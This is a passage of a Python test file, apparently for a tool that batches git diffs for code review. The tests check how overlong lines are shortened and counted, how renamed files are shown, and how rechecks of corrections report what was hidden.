    base, head = commit(root, modules | {"z.html": f"{row}Y{row}\n"})
    size = {}
    batches, complete = capture.review_diff_batches(root, base, head, size=size)
    assert [paths for paths, _ in batches] == [["m0.py"], ["m1.py"], ["m2.py"], ["m3.py"]]
    assert not complete and (size["truncated"], size["omitted"]) == (4, 2)
    assert "long_lines" not in size and "long_hidden" not in size
    # a batch holds a file with a long line, and a file in no batch has a long line with no
    # other side that could not be shown whole: only what the batch holds is counted
    commit(root, {"a.py": f'A = "{row}X{row}"\n'})
    modules = tables(**{f"n{i}": 4000 for i in range(3)})
    lone = {"z.html": f"{numbered(40_000, ';')}\n"}
    base, head = commit(root, modules | lone | {"a.py": f'A = "{row}Y{row}"\n'})
    batches, complete = capture.review_diff_batches(root, base, head, size=size)
    assert [paths for paths, _ in batches] == [["a.py"], ["n0.py"], ["n1.py"], ["n2.py"]]
    assert f"\n-{left_out(5805)}{row[-200:]}X{row[:200]}{left_out(5801)}\n" in batches[0][1]
    assert not complete and (size["truncated"], size["omitted"]) == (3, 1)
    assert (size["long_lines"], size["long_hidden"]) == ({"a.py": 2}, 0)
    # the same line is counted where it is shown: in the diff that takes the file away again
    capture.review_diff_batches(root, *commit(root, {}, ["z.html"]), size=size)
    assert (size["long_lines"], size["long_hidden"]) == ({"z.html": 1}, 40_000 - 2400)


def test_a_moved_file_with_a_long_line_is_still_shown_as_a_move_with_its_edit(repo):  # noqa: F811
    root = repo["repo"]
    start, end = numbered(40_000, ","), numbered(40_000, ";")
    commit(root, {"old/page.html": f"<head>\n{start}one{end}\n<foot>\n"})
    (root / "new").mkdir()
    capture.git(root, "mv", "old/page.html", "new/page.html")
    base, head = commit(root, {"new/page.html": f"<head>\n{start}two{end}\n<foot>\n"})
    size = {}
    ((paths, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert complete and paths == ["new/page.html"] and size["long_lines"] == {"new/page.html": 2}
    assert "\nrename from old/page.html\nrename to new/page.html\n" in text
    around = f"{left_out(39_800)}{start[-200:]}%s{end[:200]}"
    assert f"\n <head>\n-{around % 'one'}{left_out(39_800)}\n" in text
    assert f"\n+{around % 'two'}{left_out(39_800)}\n <foot>\n" in text


def test_the_recheck_of_a_correction_shows_its_long_lines_the_same_way(corrected):  # noqa: F811
    start, end = numbered(50_000, ","), numbered(50_000, ";")
    first, second = f"{start}<b>old</b>{end}", f"{start}<b>new and longer</b>{end}"
    result, rechecks = corrected(
        tables(rates=2) | {"page.html": f"{first}\n"}, {"page.html": f"{second}\n"}
    )
    # the change was reviewed whole, so the recheck is of the correction alone, in one packet
    assert result["rounds"] == 2 and sorted(rechecks) == [(0, 0)]
    shown = correction(rechecks[0, 0])
    lead, tail = left_out(49_803), left_out(49_804)
    around = f"{lead}{start[-197:]}<b>%s</b>{end[:196]}{tail}"
    assert f"\n@@ -1 +1 @@\n-{around % 'old'}\n+{around % 'new and longer'}\n" in shown
    assert "[diff truncated" not in shown and "## Diff" not in rechecks[0, 0]
    assert result["status"] == "approved" and "review_partial" not in codes(result)
    details = [n["detail"] for n in result["notes"] if n["code"] == "review_long_lines"]
    # the added line is too large for any packet: what the first review was not shown of it is
    # counted, in the result, in the developer's line and in the diagram
    assert len(first) == 100_010 > BOUND
    assert details == [
        f"the diff: 1 line(s) over 2000 characters shortened, 97610 {HIDDEN}, in page.html (1)",
        "the correction: 2 line(s) over 2000 characters shortened, nothing of the change hidden "
        "(only unchanged text was left out), in page.html (2)",
    ]
    for detail in details:
        assert f"\nnote: review_long_lines ({detail}): Lines too long to read" in compact(result)
    assert long_line_rows(result) == [f"review long lines · {details[0]}"]
    review, recheck = stages(result)
    assert (review["diff_long_lines"], review["diff_long_hidden"]) == ({"page.html": 1}, 97_610)
    assert recheck["recheck"] and recheck["correction_truncated"] == 0
    assert recheck["correction_long_lines"] == {"page.html": 2}
    assert recheck["correction_long_hidden"] == 0 and "diff_long_lines" not in recheck
